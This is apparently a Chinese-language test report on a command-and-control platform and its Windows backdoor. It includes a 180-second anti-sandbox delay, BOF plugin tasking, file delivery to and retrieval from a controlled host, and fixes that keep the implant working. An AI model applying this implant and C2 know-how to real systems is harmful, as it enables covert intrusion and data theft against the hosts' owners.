# master 任务编排缺陷修复的 Windows 实机验收（fix-master-orchestration-lookup-and-credential-ttl）

- 日期：2026-11-22
- 变更：`fix-master-orchestration-lookup-and-credential-ttl`（已归档到 `openspec/changes/archive/2026-11-22-fix-master-orchestration-lookup-and-credential-ttl`）
  （主机归属解析改为受调用方 deadline 约束的并发探测并区分「节点不可达 / 主机不存在」；
  文件投递与回传的凭据有效期按目标主机心跳间隔约定；任务日志落库副本不再保留 BOF
  参数正文、展示脱敏 fail-closed。协议面、路由下标、任务类型与桶权限均不变）
- 平台形态：master + 五类 worker 部署在 Linux 测试机 `192.168.178.155`（`/APP/xuantong`）；
  被控端是本机 Windows 11 `DESKTOP-1AM242Q`（amd64），后门由监听器按本次模板树现场编译
- 本机（Windows）已验证：`go build ./...`、单元测试、两棵 Windows 模板块测试、SDK `make check`；
  本文件的第 2–5 节是 Windows 实机结果

## 1. 部署与前置条件

### 1.1 平台部署（HEAD `128db8d` + 本次实测中的两处缺陷修复）

在测试机上用 Go 1.27.4 / `CGO_ENABLED=1` 重新构建六个节点并整体重启；
`beacons/http` 模板树同步为 HEAD 版本。构建产物 sha256：

| 节点 | sha256 |
|---|---|
| master | `2f3552b22bc8a40656f43df918b91c67a9bf18e774f9bffeb81bead47a615614` |
| fileworker | `5b9949e8f9fc5f12fa915e038f2ca87062c066833b0c608570499a0a161e8484` |
| pty / nc / proxy worker | `ff66dba7…` / `152c6c06…` / `aba22aeb…` |

监听器与 fileworker 在实测结束时的部署版本：

| 节点 | 实测末版 | 说明 |
|---|---|---|
| `http_bind_worker-dev` | `cbf05be81fa7a9c52a8e9f175a2ad0f28a74b71b03248b3d1e280a772c91119f` | 含 §4.2 的会话存活期修复 |
| `file-dev` | `5b9949e8…` | 仅部署，未改动 |

### 1.2 节点与主机

| 项 | 实测 |
|---|---|
| 监听器节点 | `http_bind_worker-dev`，`spec=http/v1`，控制面 `:27001`，gRPC `127.0.0.1:7910`，探活后 `features=["builder_v1"]` |
| 文件管理节点 | `file-dev`，`spec=file/v3`，`features=["cred_handshake_v1"]`，数据面 `192.168.178.155:27003` |
| 监听器台账 | `http_bind_worker-dev`（`127.0.0.1:7910`，活）、`demo-tcp-listener`（`127.0.0.1:7970`，连接被拒）、`xt-blackhole-listener`（`127.0.0.1:7999`，见 §2 的夹具，测试后删除） |
| 目标主机 | `6fdae08467d3fe3b77c97a7260dcb8e0`（`DESKTOP-1AM242Q`，Windows amd64，`caps` 含 `file_cred_v1` / `proc_*` / `dp_key_v1`） |
| 后门产物 | `payload_salt=e799fb640999fd02510ce91ab6a9f978`、`sha256=4eae2960…fca7`、8,101,888 字节（第一版）；修 §4.1 后重编为 `payload_salt=86896f4930cafd366ab485ecf50b819a`、`sha256=11c9cb2e…7eb29` |

> 后门有 **180 秒反沙箱延时**：进程启动后约 3 分钟才发起第一次握手。判断「后门是否上线」
> 必须留足这个窗口。

## 2. 主机归属解析（worker-registry delta）

### 2.1 场景构造

台账里保留三类监听器节点，制造「多节点、其中若干台不可达」的真实条件：

1. `http_bind_worker-dev`（`127.0.0.1:7910`）——目标主机归属的活节点；
2. `demo-tcp-listener`（`127.0.0.1:7970`）——SDK 示例节点，已停机（连接被拒）；
3. `xt-blackhole-listener`（`127.0.0.1:7999`）——测试夹具：本机起一个只 `accept` 不回包的
   TCP 黑洞，并直接在台账插入该行（`worker_time=1`，排在扫描顺序最前），模拟「拨号无响应」
   的节点。测试结束后删除该行并停掉黑洞进程。

master 在每次测试前重启，确保归属缓存为空（`Locate` 走冷解析）。

### 2.2 结果

| 用例 | 请求 | 实测 |
|---|---|---|
| 冷解析（黑洞节点排最前） | `POST /c2/gethostinfobyid`（在线 Windows 主机） | `HTTP 0.014s`，`code=200`、`online=true`；随后缓存命中 `0.006s` |
| 主机不存在（活节点能应答） | `POST /c2/loadplugin`（不存在的 hostid） | `2.01s` 后 `code=400`、`message=主机不存在或已离线` |
| 全部监听器不可达 | 停掉活节点后同一请求 | `2.01s` 后 `code=500`、`message=查询主机信息错误`；台账把活节点写成 `last_error=…connection refused` |
| 业务应答不误标离线 | 上述两次扫描后看台账 | 活节点 `last_error` 为空、`last_seen` 正常刷新；死节点/黑洞各自保留自己的传输错误 |
| 恢复 | 重启监听器 | `POST /c2/gethostinfobyid` `0.009s`、`online=true`，主机会话自动恢复 |

**结论**：冷解析耗时 14ms，与「黑洞节点排最前 + 一台连接被拒」无关——解析不再是
「每节点固定超时 × 节点数」的串行扫描；「节点不可达」与「主机不存在」在接口上分别是
500 与 400，且节点回 `NOT_FOUND` 不会被写成离线原因。

## 3. Windows 0xA8 BOF 加载（worker-sdk delta）

### 3.1 插件与任务

插件 `xtbofprobe`（`id=c430424f-c7c7-4578-a93d-1389a9bcf54d`，`filetype=bof`、`entry=go`，
`args` 声明一个 `Z` 类型 `token`）用 mingw 编译成 COFF，再用 **PowerShell `Compress-Archive`**
打包（条目分隔符是反斜杠，同时回归上一提交的 zip 分隔符修复）。加工登记成功。

下发参数 `{"token":"WIN-BOF-QUEUE-ORIGINAL-OK-7c31d9e4"}` 打包后 38 字节：

```
POST /api/v1/c2/loadplugin
{"hostid":"6fdae084…","pluginid":"c430424f…","fileworker":"file-dev",
 "params":{"token":"WIN-BOF-QUEUE-ORIGINAL-OK-7c31d9e4"}}
→ {"code":200,"message":"下达任务成功！请耐心等待任务执行！","task_id":"9f8030e4-f31e-4d49-a4f9-161e44572fab"}
```

### 3.2 结果

主机任务日志（`POST /c2/gettasklog`，按 `task_id` 精确匹配）：

```
type=0xA8  action=加载插件  summary=插件（bof/go） 参数 38 字节
task_content=192.168.178.155:27003|***|bof|go|<已隐藏 38 字节>
result=xtbofprobe: entry reached, args_len=38
       xtbofprobe: token_len=34 token=WIN-BOF-QUEUE-ORIGINAL-OK-7c31d9e4
```

监听器库 `c2_task_log` 同一行（hexdump 首段）：

```
3139322E…7C2A2A2A7C626F667C676F7C3CE5B7B2E99A90E8978F20333820E5AD97E88A823E
= 192.168.178.155:27003|***|bof|go|<已隐藏 38 字节>
```

另用修复 §4.1 后重编的后门复跑一次（任务 `1a0c0a80…`，参数 44 字节、token
`WIN-BOF-QUEUE-ORIGINAL-OK-FIXED-TEMPLATE`），断言一致：

```
task_content=192.168.178.155:27003|***|bof|go|<已隐藏 44 字节>
result=xtbofprobe: entry reached, args_len=44
       xtbofprobe: token_len=40 token=WIN-BOF-QUEUE-ORIGINAL-OK-FIXED-TEMPLATE
```

**结论**：监听器落库副本只有字节数占位符，凭据段是 `***`；被控端仍收到逐字节完整的
参数包（BOF 打印出完整 token 与准确的 38/44 字节长度），证明「落库脱敏不影响入队与送达」。

## 4. Windows 0xA5 文件投递（file-transfer delta）

### 4.1 首次失败：Windows 目录「只读」属性被当成不可写

第一版后门（`payload_salt=e799…`）投递 `a5-probe.txt` 到 `C:\Users\15277\Desktop`：

```
HTTP 200 {"code":200,"task_id":"e38f2af3-9d29-4e8e-b1bc-30c37bb1d4df"}
result=目标目录 C:\Users\15277\Desktop\ 无法访问
```

目标目录确实存在且可写。定位到后门模板的预检：

```go
if info_file.Mode()&os.ModePerm&os.FileMode(0200) <= 0 { ... }
```

Windows 资源管理器会给 Desktop / Documents 这类系统目录置「只读」属性，Go 的 `os.Stat`
把该属性映射成去掉写位（实测该目录 `mode=dr-xr-xr-x`、`perm=0555`）。它只表示文件夹定制，
**不是写权限**；用 POSIX 写位判定会把可写目录误杀，且失败发生在数据面握手之前，一个字节
都不传输。

**修复**（两棵 Windows 模板树 `core/fileopt.go`）：新增 `targetDirWritable(mode)`，Windows 上
跳过写位预检、由后续 `os.Create` 的真实写入错误兜底，其它平台保持 POSIX 判定；同时补
`TestTargetDirWritableAcceptsReadOnlyAttribute`（`os.Chmod(0555)` 后仍判可写）。
`Windows` 与 `ShellCode/Windows` 两棵树同步修改，两棵树 `go test ./core/` 全绿。

修复后用新产物（`payload_salt=86896f…`）重投同一路径，成功（见 §4.3）。

### 4.2 第二次失败：0x002 调大心跳后会话存活期没有跟上

修复目录判定后，按计划把心跳调到 900 秒再投递。`settime` 成功、主机 `sleep_time=900`，
但约 2 分钟后主机在控制台变成离线，后续 `uploadtohost` 直接被拒：

```
{"code":400,"message":"主机不在线"}
```

定位到监听器 `hostmgr`：会话存活期 `SessionTTL(SleepSeconds, Jitter)` 在握手时按当时的
sleep（10 秒）算好；`RstTask` 收到 0x002 的结果只更新了库里的 `sleep_time`，没有更新
**内存会话的 SleepSeconds**。于是会话按旧值在约 120 秒后到期被淘汰，主机在两次心跳之间
被判离线——`SendCommand` 的 `hostOnline` 校验也就再也过不去，凭据 TTL 再长也没有意义。

**修复**：`hostmgr.Manager.SetSessionSleep`（按新 sleep 重算 `Expires`）并在 `RstTask` 里
于 `Touch` 之前调用；补 `TestSetSessionSleepFollowsReportedInterval`（会话截止时间必须
≈ `SessionTTL(900,20)`，而不是旧的 120 秒）。这与 `openspec/specs/beacon-scheduling`
的「0x002 后在线余量更新」要求一致——原实现只刷新了库里的 `sleep_time`，没有兑现
「后续在线状态按新的 sleep 与 jitter 余量判定」。监听器重新构建部署后复测：

```
settime 900 → sleep_time=900
T+150s  online=true  sleep_time=900
T+210s  online=true  sleep_time=900   （旧实现 120s 就会判离线）
```

### 4.3 心跳 900 秒下的投递（凭据 TTL 2700 秒）

干净重启后门（默认 10 秒）→ 上线（`pid=13528`）→ `settime 900` → 等 40 秒让异步
0x002 生效进入 900 秒睡眠 → 投递第三个探针文件：

```
POST /api/v1/c2/uploadtohost
{"id":"6fdae084…","target_path":"C:\\Users\\15277\\Desktop",
 "filename":"a5-ttl-probe3.txt","filetime":"9bb9c28a-4f38-4c82-9eea-528406a40287"}
→ {"code":200,"message":"下达任务成功！请耐心等待任务执行！","task_id":"8759734b-4da7-4903-b783-793d33a40953"}
```

（授权时刻 `2026-11-22T19:56:19+08:00`，此时主机 `sleep_time=900`，master 按
`credentialTTL(900)=2700` 秒铸发 PULL 凭据。）

后门在 900 秒心跳下进入睡眠，取件发生在授权后 **1005 秒**
（`2026-11-22T20:13:04+08:00`，任务队列时间 `19:56:20`）：

```
type=0xA5  action=投递文件  summary=a5-ttl-probe3.txt → C:\Users\15277\Desktop\
task_content=192.168.178.155:27003|***|a5-ttl-probe3.txt|C:\Users\15277\Desktop\
result=上传成功！
```

落地文件 `C:\Users\15277\Desktop\a5-ttl-probe3.txt` 为 6211 字节，sha256
`453e8ac21f652754599b5f0aaa4245147240c934eb951bbb943fcbc9570ae8c2`，与源文件一致。
授权到取件的 1005 秒已经超过旧实现 600 秒的默认有效期——旧行为下凭据会先过期，
任务取到后握手失败；本次按 `credentialTTL(900)=2700` 秒铸发，覆盖了 900 秒心跳的
整个取件窗口（实测 1005 秒，仍在 2700 秒内）。

同一条记录在监听器 `c2_task_log` 里的落库副本与展示一致（凭据段 `***`）：

```
8759734b-4da7-4903-b783-793d33a40953|0xA5|192.168.178.155:27003|***|a5-ttl-probe3.txt|C:\Users\15277\Desktop\|上传成功！
```

**结论**：Windows 后端在 900 秒心跳下仍能在取件窗口内完成数据面握手；凭据有效期确实
跟随目标主机心跳间隔放大，而不是沿用文件节点 600 秒的默认值。

## 5. 0xA6 回传回归（Windows）

在调大心跳前用 10 秒心跳做一次回传，确认文件面握手在 Windows 后端同样可用：

```
POST /api/v1/c2/downfileonhost
{"id":"6fdae084…","target_path":"C:\\Users\\15277\\AppData\\Local\\Temp\\xt-a6-source.txt"}
→ task_id=5e4ee3a6-0c9b-473c-8e81-48811bdc1d2a
result=下载成功！   task_content=192.168.178.155:27003|***|C:\Users\…\xt-a6-source.txt
```

文件节点 `data/sync/7e75e6e1-…` 的 sha256 为
`f25b5f9f1aac01a07fa2569c1853e6ce6a9cd71de5a2f00c8ded02d5aa3f633c`，与源文件一致；
同步元数据 `id=408d0a6a…`、`filename=xt-a6-source.txt`。

## 6. 质量门禁（本机 Windows）

| 项 | 结果 |
|---|---|
| `go build ./...` | 通过 |
| `go vet ./...` | 仅 `pkg/bof` 既有的 4 条 `unsafe.Pointer` 告警（本次未触碰） |
| `go test ./internal/... ./pkg/...` | 除 3 条既有 Windows 环境用例外全部通过：`internal/master/deploy` 的 `TestInstallScriptHasUnixLineEndings`（checkout 行尾）与 `TestUploadDetectsChecksumMismatch`（本机 SSH 测试环境）、`pkg/model` 的 `TestCheckpointTruncatesWAL`（Windows 文件占用清理） |
| 两棵 Windows 模板块 `go test ./core/` | 通过（含新增的只读属性用例与既有重命名/建目录用例） |
| `cd sdk && make check` | 通过（fmt-check + vet + test） |
| `openspec validate --all` | 33 项通过，0 失败（归档前） |

## 7. 已知限制

- **修复 §4.1 / §4.2 需要重新编译并部署载荷 / 升级监听器**：Windows 目录判定在模板块里，
  存量后门仍是旧行为；会话存活期修复在监听器二进制里，旧监听器仍会在调大心跳后把主机
  判离线。
- **0x002 生效后有一轮竞态窗口**：后门任务在 goroutine 里执行，主循环可能按旧 sleep 多跑
  一轮（≤1 个旧心跳周期）。本验收通过「等 40 秒再投递」规避；产品行为不变。
- **Desktop / Documents 的只读属性**：修复后 Windows 不再用写位预判，真正的写入失败
  （ACL 拒绝）由 `os.Create` 报错并回报「文件传输失败+错误」，不会误报成目录不可访问。
- **黑洞节点是测试夹具**：`xt-blackhole-listener` 直接写台账、不在正常运维路径上；
  测试结束已删除。
